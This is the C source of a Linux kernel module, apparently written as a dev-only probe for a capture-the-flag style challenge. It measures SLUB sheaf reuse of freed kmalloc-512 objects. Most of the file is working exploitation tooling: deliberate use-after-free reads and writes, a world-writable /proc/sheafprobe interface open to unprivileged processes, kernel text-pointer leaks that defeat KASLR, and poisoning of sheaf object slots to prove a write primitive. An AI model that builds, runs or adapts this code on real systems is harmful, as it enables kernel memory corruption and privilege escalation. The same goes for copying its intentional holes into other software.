// SPDX-License-Identifier: GPL-2.0
/*
 * sheafprobe.c - DEV-ONLY probe, never shipped to players.
 *
 * Questions it answers for the scalar-only result path:
 *   1. after the npu driver's request block (kzalloc(512), kmalloc-512) is freed
 *      and left dangling, can an unprivileged seccomp'd process reliably get a
 *      SLUB *sheaf* allocated into that hole?
 *   2. which cache's sheaf is it, and what does each of the twelve-odd 8-byte
 *      words a stale msgid slot can reach actually hold?
 *   3. is word +8 ever a kernel *text* pointer (rcu_head.func == rcu_free_sheaf
 *      while the sheaf is queued for its RCU free)? That is the KASLR leak.
 *   4. does poisoning objects[i] with the challenge's 8-byte write actually get
 *      that pointer handed out as a maple node?  (the write primitive)
 *
 * It reproduces the driver's exact shape: kzalloc(size, GFP_KERNEL), fill with a
 * pattern, kfree(), keep the pointer, then read/write it later (a UAF - this
 * module is not for the KASAN kernel).
 *
 * /proc/sheafprobe is 0666 so the measurement can be driven by uid 1000 under
 * the challenge's seccomp filter, using only open/read/write:
 *   write "hole [size]"  allocate+fill+free the hole (default 512)
 *   write "peek"         snapshot the hole; read back a one-line verdict
 *   write "poke <i>"     UAF-write objects[i] = a probe-owned canary object
 *   write "check"        report whether the canary was handed out as a node
 *   read                 the last command's report
 */
#include <linux/module.h>
#include <linux/proc_fs.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/mm.h>
#include <linux/maple_tree.h>
#include <linux/mm_types.h>
#include <linux/pipe_fs_i.h>

#define PROBE_MAX   512
#define PROBE_PAT   0xA5
#define CANARY_SZ   256
#define CANARY_PAT  0x5C

/* the request-block geometry the challenge's driver has */
#define RQ_STRIDE     8
#define RQ_OFF_SCALAR 0

/* mm/slub.c: struct slab_sheaf (header is 32 bytes, then objects[]) */
struct probe_sheaf {
	union {
		struct rcu_head rcu_head;
		struct list_head barn_list;
		struct {
			unsigned int capacity;
			bool pfmemalloc;
		};
	};
	struct kmem_cache *cache;
	unsigned int size;
	int node;
	void *objects[];
};

static void *hole;              /* dangling pointer into the freed object */
static size_t hole_size = PROBE_MAX;
static unsigned char snap[PROBE_MAX];
static char report[4096];
static size_t report_len;
static DEFINE_MUTEX(probe_lock);

static void *canary;            /* probe-owned object we poison objects[i] with */
static int canary_idx = -1;

/* kernel text, after KASLR: [0xffffffff80000000, 0xffffffffc0000000) */
static bool looks_text(u64 v)
{
	return v >= 0xffffffff80000000ULL && v < 0xffffffffc0000000ULL;
}

/* plausible direct-map / kernel-heap pointer */
static bool looks_kptr(u64 v)
{
	return v >= 0xffff800000000000ULL && v < 0xffffffff80000000ULL && (v & 7) == 0;
}

static void do_hole(size_t size)
{
	void *p;

	if (size < 64 || size > PROBE_MAX)
		size = PROBE_MAX;
	p = kzalloc(size, GFP_KERNEL);
	if (!p) {
		hole = NULL;
		return;
	}
	memset(p, PROBE_PAT, size);
	hole = p;
	hole_size = size;
	kfree(p);               /* the hole is now a dangling pointer */
}

/* ---- multi-hole oracle: hold many dangling holes, drain once, scan all ---- */
#define MAX_HOLES 1024
static void *holes[MAX_HOLES];
static int nholes;

static void do_holes(unsigned long n)
{
	int i;

	for (i = 0; i < nholes; i++)
		holes[i] = NULL;
	nholes = 0;
	if (n > MAX_HOLES)
		n = MAX_HOLES;
	for (i = 0; i < (int)n; i++) {
		void *p = kzalloc(PROBE_MAX, GFP_KERNEL);

		if (!p)
			break;
		memset(p, PROBE_PAT, PROBE_MAX);
		holes[i] = p;
	}
	nholes = i;
	for (i = 0; i < nholes; i++)
		kfree(holes[i]);   /* nholes dangling ptrs on the kmalloc-512 freelist */
}

/* does this freed hole now read back as a filled maple/vma sheaf? */
static bool hole_is_sheaf(void *h)
{
	struct probe_sheaf *sh = h;
	unsigned int i, cap, live = 0;

	cap = (PROBE_MAX - offsetof(struct probe_sheaf, objects)) / sizeof(void *);
	if (!looks_kptr((u64)sh->cache) || sh->size == 0 || sh->size > 64)
		return false;
	for (i = 0; i < cap; i++)
		if (looks_kptr((u64)sh->objects[i]))
			live++;
	return live >= 2;
}

static void do_scan(void)
{
	int i, sheaves = 0, untouched = 0, other = 0, first = -1;

	for (i = 0; i < nholes; i++) {
		unsigned char *c = holes[i];
		int u = 1, k;

		if (!c)
			continue;
		if (hole_is_sheaf(c)) {
			sheaves++;
			if (first < 0)
				first = i;
			continue;
		}
		for (k = 0; k < 64; k++)
			if (c[k] != PROBE_PAT) { u = 0; break; }
		if (u)
			untouched++;
		else
			other++;
	}
	report_len = scnprintf(report, sizeof(report),
		"V=scan holes=%d sheaves=%d untouched=%d other=%d first=%d\n",
		nholes, sheaves, untouched, other, first);
}

static void do_peek(void)
{
	struct probe_sheaf *sh = (struct probe_sheaf *)snap;
	unsigned int live = 0, i, cap;
	const char *kind;
	size_t untouched = 0;
	char *w = report;
	u64 *words = (u64 *)snap;
	size_t lim = sizeof(report);

	if (!hole) {
		report_len = scnprintf(report, lim, "V=nohole\n");
		return;
	}

	/* UAF read of the freed object, exactly like the challenge's stale slot */
	memcpy(snap, hole, hole_size);

	for (i = 0; i < hole_size; i++)
		if (snap[i] == PROBE_PAT)
			untouched++;

	cap = (hole_size - offsetof(struct probe_sheaf, objects)) / sizeof(void *);
	for (i = 0; i < cap; i++)
		if (looks_kptr((u64)sh->objects[i]))
			live++;

	kind = "other";
	if (untouched == hole_size)
		kind = "untouched";
	else if (looks_kptr((u64)sh->cache) && sh->size <= 64 && live >= 2)
		kind = "sheaf";

	w += scnprintf(w, lim - (w - report),
		       "V=%s untouched=%zu objptrs=%u/%u size=%u node=%d "
		       "objsz=%u w0=%016llx w8=%016llx t0=%d t8=%d\n",
		       kind, untouched, live, cap, sh->size, sh->node,
		       strcmp(kind, "sheaf") ? 0 : kmem_cache_size(sh->cache),
		       words[0], words[1],
		       looks_text(words[0]), looks_text(words[1]));

	/* symbolise the two union words - a text pointer here names the RCU
	 * callback the sheaf is queued with, which is the whole KASLR story */
	if (looks_text(words[0]) || looks_text(words[1]))
		w += scnprintf(w, lim - (w - report), "SYM w0=%ps w8=%ps\n",
			       (void *)words[0], (void *)words[1]);

	/* every word a stale msgid slot can reach, with its sheaf meaning */
	w += scnprintf(w, lim - (w - report), "WORDS");
	for (i = RQ_OFF_SCALAR; i + 8 <= hole_size; i += RQ_STRIDE)
		w += scnprintf(w, lim - (w - report), " f%u/+%u=%016llx",
			       (i - RQ_OFF_SCALAR) / RQ_STRIDE, i,
			       *(u64 *)(snap + i));
	w += scnprintf(w, lim - (w - report), "\n");
	report_len = w - report;
}

/*
 * The challenge's write primitive, exactly: one 8-byte store into the freed
 * chunk at RQ_OFF_SCALAR + frame*RQ_STRIDE. Here we aim it at objects[i] and
 * store a pointer to a probe-owned 256-byte object filled with a pattern. If
 * the sheaf hands that entry out, mas_pop_node() memsets the "node" to 0 and
 * the maple tree writes into it - so a clobbered canary proves the primitive.
 */
static void do_poke(unsigned long i)
{
	size_t off = offsetof(struct probe_sheaf, objects) + i * sizeof(void *);

	if (!hole) {
		report_len = scnprintf(report, sizeof(report), "V=nohole\n");
		return;
	}
	if (off + 8 > hole_size || (off - RQ_OFF_SCALAR) % RQ_STRIDE) {
		report_len = scnprintf(report, sizeof(report),
				       "V=badidx i=%lu off=%zu\n", i, off);
		return;
	}
	kfree(canary);
	canary = kmalloc(CANARY_SZ, GFP_KERNEL);
	if (!canary) {
		report_len = scnprintf(report, sizeof(report), "V=nocanary\n");
		return;
	}
	memset(canary, CANARY_PAT, CANARY_SZ);
	canary_idx = i;
	*(u64 *)((unsigned char *)hole + off) = (u64)canary;   /* the write */
	report_len = scnprintf(report, sizeof(report),
			       "V=poked i=%lu off=%zu canary=%px\n",
			       i, off, canary);
}

static void do_check(void)
{
	unsigned char *c = canary;
	size_t intact = 0, zero = 0, i;

	if (!c) {
		report_len = scnprintf(report, sizeof(report), "V=nocanary\n");
		return;
	}
	for (i = 0; i < CANARY_SZ; i++) {
		if (c[i] == CANARY_PAT)
			intact++;
		else if (!c[i])
			zero++;
	}
	report_len = scnprintf(report, sizeof(report),
			       "V=%s idx=%d intact=%zu zero=%zu HEAD %*phN\n",
			       intact == CANARY_SZ ? "canary-intact" : "canary-CONSUMED",
			       canary_idx, intact, zero, 64, c);
}

static ssize_t probe_write(struct file *f, const char __user *ubuf,
			   size_t len, loff_t *off)
{
	char cmd[32] = {0};
	size_t n = min(len, sizeof(cmd) - 1);
	unsigned long v = 0;

	if (copy_from_user(cmd, ubuf, n))
		return -EFAULT;

	mutex_lock(&probe_lock);
	if (!strncmp(cmd, "holes", 5)) {
		if (kstrtoul(strim(cmd + 5), 0, &v))
			v = 256;
		do_holes(v);
		report_len = scnprintf(report, sizeof(report),
				       "V=holes n=%d\n", nholes);
	} else if (!strncmp(cmd, "scan", 4)) {
		do_scan();
	} else if (!strncmp(cmd, "hole", 4)) {
		if (kstrtoul(strim(cmd + 4), 0, &v))
			v = PROBE_MAX;
		do_hole(v);
		report_len = scnprintf(report, sizeof(report), "V=hole size=%zu\n",
				       hole_size);
	} else if (!strncmp(cmd, "peek", 4)) {
		do_peek();
	} else if (!strncmp(cmd, "poke", 4)) {
		if (kstrtoul(strim(cmd + 4), 0, &v))
			v = 31;
		do_poke(v);
	} else if (!strncmp(cmd, "check", 5)) {
		do_check();
	} else {
		mutex_unlock(&probe_lock);
		return -EINVAL;
	}
	mutex_unlock(&probe_lock);
	return len;
}

static ssize_t probe_read(struct file *f, char __user *ubuf, size_t len,
			  loff_t *off)
{
	ssize_t ret;

	mutex_lock(&probe_lock);
	ret = simple_read_from_buffer(ubuf, len, off, report, report_len);
	mutex_unlock(&probe_lock);
	return ret;
}

static const struct proc_ops probe_ops = {
	.proc_read  = probe_read,
	.proc_write = probe_write,
	.proc_lseek = default_llseek,
};

static int __init probe_init(void)
{
	if (!proc_create("sheafprobe", 0666, NULL, &probe_ops))
		return -ENOMEM;
	pr_info("SHEAFPROBE ready: sheaf hdr=%zu B, maple_node=%zu B, vm_area_struct=%zu B\n",
		offsetof(struct probe_sheaf, objects),
		sizeof(struct maple_node), sizeof(struct vm_area_struct));
	pr_info("SHEAFPROBE vma: vm_start=%zu vm_end=%zu vm_mm=%zu vm_page_prot=%zu vm_flags=%zu vm_ops=%zu vm_pgoff=%zu vm_file=%zu\n",
		offsetof(struct vm_area_struct, vm_start),
		offsetof(struct vm_area_struct, vm_end),
		offsetof(struct vm_area_struct, vm_mm),
		offsetof(struct vm_area_struct, vm_page_prot),
		offsetof(struct vm_area_struct, vm_flags),
		offsetof(struct vm_area_struct, vm_ops),
		offsetof(struct vm_area_struct, vm_pgoff),
		offsetof(struct vm_area_struct, vm_file));
	pr_info("SHEAFPROBE kfree=%px (text anchor)\n", (void *)kfree);
	pr_info("SHEAFPROBE sizeof(struct page)=%zu sizeof(struct pipe_buffer)=%zu\n",
		sizeof(struct page), sizeof(struct pipe_buffer));
	return 0;
}

static void __exit probe_exit(void)
{
	remove_proc_entry("sheafprobe", NULL);
	kfree(canary);
}

module_init(probe_init);
module_exit(probe_exit);
MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("dev-only: measure sheaf reuse of a freed kmalloc-512 object");
